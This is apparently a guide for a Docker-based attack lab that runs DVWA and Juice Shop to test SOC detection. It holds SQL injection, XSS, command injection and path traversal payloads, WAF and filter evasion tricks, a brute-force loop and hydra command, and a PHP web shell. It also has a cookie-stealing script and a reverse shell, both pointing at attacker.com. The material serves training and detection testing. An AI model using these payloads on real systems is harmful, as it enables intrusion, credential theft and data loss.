# 🎯 Attack Lab Testing Guide

Complete guide for testing security attacks against vulnerable applications in a safe, controlled environment.

## Overview

This attack lab provides a safe environment to:
- Test real security vulnerabilities
- Validate SOC detection capabilities  
- Practice incident response procedures
- Learn attack patterns and signatures

## Lab Environment

### Applications Available

| Application | Port | Description | Vulnerabilities |
|-------------|------|-------------|-----------------|
| **OWASP Juice Shop** | 3002 | Modern web app | OWASP Top 10, JWT, NoSQL injection |
| **DVWA** | 8080 | Classic vulnerable app | SQL injection, XSS, file upload |
| **Lab Portal** | 9000 | Attack dashboard | Centralized access point |

### Network Architecture

```
┌─────────────────────────────────────────────────────────────┐
│  Host Network (Your Computer)                                │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────────────┐  │
│  │ SOC Dashboard│  │ Attack Lab  │  │ Vulnerable Apps     │  │
│  │ :3000       │  │ Portal :9000│  │ Juice:3002 DVWA:8080│  │
│  └─────────────┘  └─────────────┘  └─────────────────────┘  │
└─────────────────────────────────────────────────────────────┘
                               │
┌─────────────────────────────────────────────────────────────┐
│  Isolated Lab Network (Docker)                              │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────────────┐  │
│  │   Backend   │  │ Log Collector│  │    Database         │  │
│  │   :4000     │  │   Agent     │  │    :5432            │  │
│  └─────────────┘  └─────────────┘  └─────────────────────┘  │
└─────────────────────────────────────────────────────────────┘
```

## Quick Start

### 1. Start the Lab

```bash
# Start complete attack lab environment
./start-attack-lab.sh

# Or start individual components
docker-compose up -d
```

### 2. Access Points

- **Attack Lab Portal**: http://localhost:9000
- **SOC Dashboard**: http://localhost:3000  
- **Juice Shop**: http://localhost:3002
- **DVWA**: http://localhost:8080

### 3. Default Credentials

- **DVWA**: `admin` / `password`
- **SOC Dashboard**: `admin` / `admin123`

## Attack Scenarios

### 1. SQL Injection Testing

#### Target: DVWA SQL Injection Module

**Setup:**
1. Open DVWA: http://localhost:8080
2. Login with `admin` / `password`
3. Navigate to "SQL Injection"
4. Set security level to "Low"

**Attack Payloads:**

```sql
-- Basic SQLi test
' OR '1'='1

-- Union-based injection
' UNION SELECT user, password FROM users--

-- Time-based blind SQLi
' OR SLEEP(5)--

-- Error-based SQLi
' AND (SELECT COUNT(*) FROM information_schema.tables)>0--
```

**Testing Steps:**
1. Enter payload in User ID field
2. Submit form
3. Check SOC dashboard for alerts
4. Verify log detection in backend

**Expected Detection:**
- Alert Type: `sql_injection`
- Severity: `high`
- Source: Web logs from DVWA

#### Target: Juice Shop

**Setup:**
1. Open Juice Shop: http://localhost:3002
2. Navigate to login page
3. Open browser developer tools

**Attack Payloads:**

```sql
-- Login bypass
admin'--
' OR 1=1--
admin' OR '1'='1

-- Search injection
')) UNION SELECT * FROM Users--
```

### 2. Cross-Site Scripting (XSS)

#### Target: DVWA XSS Module

**Setup:**
1. DVWA → XSS (Reflected)
2. Security level: Low

**Attack Payloads:**

```html
<!-- Basic XSS -->
<script>alert('XSS')</script>

<!-- Cookie stealing -->
<script>document.location='http://attacker.com/steal.php?cookie='+document.cookie</script>

<!-- DOM manipulation -->
<img src=x onerror=alert('XSS')>

<!-- Event handler XSS -->
<body onload=alert('XSS')>
```

#### Target: Juice Shop

**Setup:**
1. Navigate to customer feedback
2. Try XSS in comment field

**Attack Payloads:**

```html
<iframe src="javascript:alert('XSS')">
<svg onload=alert('XSS')>
<script>fetch('/api/users').then(r=>r.json()).then(console.log)</script>
```

### 3. Brute Force Attacks

#### Target: DVWA Brute Force Module

**Setup:**
1. DVWA → Brute Force
2. Security level: Low

**Attack Method:**

```bash
# Using curl for brute force
for password in password admin 123456 letmein; do
    curl -X POST "http://localhost:8080/vulnerabilities/brute/" \
         -d "username=admin&password=$password&Login=Login" \
         -b "PHPSESSID=your_session_id"
    sleep 1
done
```

**Manual Testing:**
1. Try common passwords: `admin`, `password`, `123456`
2. Monitor failed attempts in SOC
3. Check for brute force detection

#### Target: Juice Shop Login

**Attack Method:**

```bash
# Automated brute force with hydra (if installed)
hydra -l admin -P /usr/share/wordlists/rockyou.txt localhost -s 3002 http-post-form "/rest/user/login:email=^USER^&password=^PASS^:Invalid"
```

### 4. File Upload Attacks

#### Target: DVWA File Upload

**Setup:**
1. DVWA → File Upload
2. Security level: Low

**Attack Files:**

Create `shell.php`:
```php
<?php
if(isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
?>
```

Create `test.jpg.php`:
```php
<?php phpinfo(); ?>
```

**Testing Steps:**
1. Upload malicious PHP file
2. Access uploaded file
3. Check for file upload detection

### 5. Command Injection

#### Target: DVWA Command Injection

**Setup:**
1. DVWA → Command Injection
2. Security level: Low

**Attack Payloads:**

```bash
# Basic command injection
127.0.0.1; cat /etc/passwd

# Multiple commands
127.0.0.1 && whoami

# Reverse shell attempt
127.0.0.1; bash -i >& /dev/tcp/attacker.com/4444 0>&1

# File system exploration
127.0.0.1; ls -la /var/www/html
```

### 6. Path Traversal

#### Target: DVWA File Inclusion

**Setup:**
1. DVWA → File Inclusion
2. Security level: Low

**Attack Payloads:**

```
# Basic path traversal
../../../etc/passwd

# Windows path traversal
..\..\..\..\windows\system32\drivers\etc\hosts

# Null byte injection
../../../etc/passwd%00

# URL encoded
..%2F..%2F..%2Fetc%2Fpasswd
```

## Advanced Attack Scenarios

### 1. Multi-Stage Attack Campaign

**Scenario**: Simulate APT-style attack

```bash
# Stage 1: Reconnaissance
curl -s http://localhost:3002/robots.txt
curl -s http://localhost:8080/sitemap.xml

# Stage 2: Initial compromise (SQLi)
curl -X POST "http://localhost:8080/vulnerabilities/sqli/" \
     -d "id=' UNION SELECT user,password FROM users--&Submit=Submit"

# Stage 3: Privilege escalation
curl -X POST "http://localhost:8080/vulnerabilities/exec/" \
     -d "ip=127.0.0.1; sudo cat /etc/shadow&Submit=Submit"

# Stage 4: Persistence attempt
curl -X POST "http://localhost:8080/vulnerabilities/upload/" \
     -F "uploaded=@backdoor.php"
```

### 2. Automated Attack Tools

#### Using OWASP ZAP

```bash
# Start ZAP in daemon mode
zap.sh -daemon -port 8090

# Spider the application
curl "http://localhost:8090/JSON/spider/action/scan/?url=http://localhost:3002"

# Active scan
curl "http://localhost:8090/JSON/ascan/action/scan/?url=http://localhost:3002"
```

#### Using Nikto

```bash
# Scan Juice Shop
nikto -h http://localhost:3002

# Scan DVWA
nikto -h http://localhost:8080
```

#### Using SQLMap

```bash
# Test DVWA SQLi
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" \
       --cookie="PHPSESSID=your_session" \
       --dbs

# Test Juice Shop
sqlmap -u "http://localhost:3002/rest/products/search?q=test" \
       --level=5 --risk=3
```

## Monitoring and Detection

### 1. Real-Time Monitoring

**SOC Dashboard Views:**
1. **Live Alerts Feed**: Real-time attack detection
2. **Attack Timeline**: Chronological view of events
3. **Threat Intelligence**: IP reputation and patterns
4. **Agent Status**: Log collector health

### 2. Log Analysis

**Check Raw Logs:**
```bash
# View lab log collector logs
docker-compose logs -f lab-log-collector

# View nginx access logs
docker exec lab-proxy tail -f /var/log/nginx/access.log

# View specific app logs
docker exec lab-proxy tail -f /var/log/nginx/juice-shop.log
docker exec lab-proxy tail -f /var/log/nginx/dvwa.log
```

### 3. Detection Validation

**Verify Detection Rules:**

```bash
# Check if SQLi detection works
curl "http://localhost:3002/api/test-sqli?id=' OR 1=1--"

# Check XSS detection
curl "http://localhost:9000/api/test-xss?input=<script>alert('test')</script>"

# Generate brute force pattern
for i in {1..10}; do
    curl -X POST "http://localhost:8080/login" \
         -d "username=admin&password=wrong$i"
    sleep 1
done
```

## Custom Attack Development

### 1. Create Custom Payloads

**SQL Injection Payloads:**
```sql
-- Time-based detection evasion
SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END

-- WAF bypass techniques
/*!50000SELECT*/ * FROM users
SELECT/*comment*/password/*comment*/FROM/*comment*/users
```

**XSS Payloads:**
```html
<!-- Filter evasion -->
<img src="x" onerror="eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))">

<!-- Context-specific XSS -->
';alert('XSS');//
</script><script>alert('XSS')</script>
```

### 2. Automated Attack Scripts

**Python Attack Script:**
```python
#!/usr/bin/env python3
import requests
import time
import random

# Target applications
targets = [
    "http://localhost:3002",
    "http://localhost:8080"
]

# SQL injection payloads
sqli_payloads = [
    "' OR '1'='1",
    "' UNION SELECT NULL--",
    "'; DROP TABLE users--"
]

def test_sqli(target, payload):
    """Test SQL injection"""
    try:
        response = requests.get(f"{target}/search?q={payload}")
        print(f"SQLi test: {target} - Status: {response.status_code}")
    except Exception as e:
        print(f"Error: {e}")

def main():
    """Run automated attack tests"""
    for target in targets:
        for payload in sqli_payloads:
            test_sqli(target, payload)
            time.sleep(random.uniform(1, 3))

if __name__ == "__main__":
    main()
```

## Safety and Best Practices

### 1. Network Isolation

- All vulnerable apps run in isolated Docker network
- No external internet access from containers
- Host firewall rules prevent external connections

### 2. Data Protection

- Use only test data in vulnerable applications
- No real credentials or sensitive information
- Regular cleanup of uploaded files

### 3. Resource Management

```bash
# Monitor resource usage
docker stats

# Clean up containers
docker-compose down --volumes --remove-orphans

# Remove unused images
docker image prune -f
```

### 4. Legal and Ethical Guidelines

- **Only test applications you own or have permission to test**
- **Never use these techniques against production systems**
- **Respect responsible disclosure for real vulnerabilities**
- **Use knowledge for defensive purposes only**

## Troubleshooting

### Common Issues

1. **Containers not starting**
   ```bash
   # Check Docker daemon
   sudo systemctl status docker
   
   # Check logs
   docker-compose logs
   ```

2. **No alerts generated**
   ```bash
   # Verify log collector is running
   docker-compose logs lab-log-collector
   
   # Check backend connectivity
   curl http://localhost:4000/api/stats
   ```

3. **Applications not accessible**
   ```bash
   # Check port bindings
   docker-compose ps
   
   # Verify network connectivity
   docker network ls
   ```

### Performance Optimization

```bash
# Increase Docker resources
# Edit Docker Desktop settings:
# - Memory: 4GB minimum
# - CPU: 2 cores minimum

# Optimize container startup
docker-compose up -d --scale agent-1=1 --scale agent-2=1
```

## Learning Resources

### 1. Vulnerability Databases
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [CWE Database](https://cwe.mitre.org/)
- [CVE Details](https://www.cvedetails.com/)

### 2. Attack Techniques
- [MITRE ATT&CK Framework](https://attack.mitre.org/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)

### 3. Detection and Response
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)
- [SANS Detection Engineering](https://www.sans.org/cyber-security-courses/detection-engineering/)

---

## Support and Feedback

For questions about the attack lab:
1. Check container logs: `docker-compose logs`
2. Verify service status: `docker-compose ps`
3. Test connectivity: `curl http://localhost:9000`
4. Review SOC alerts for detection validation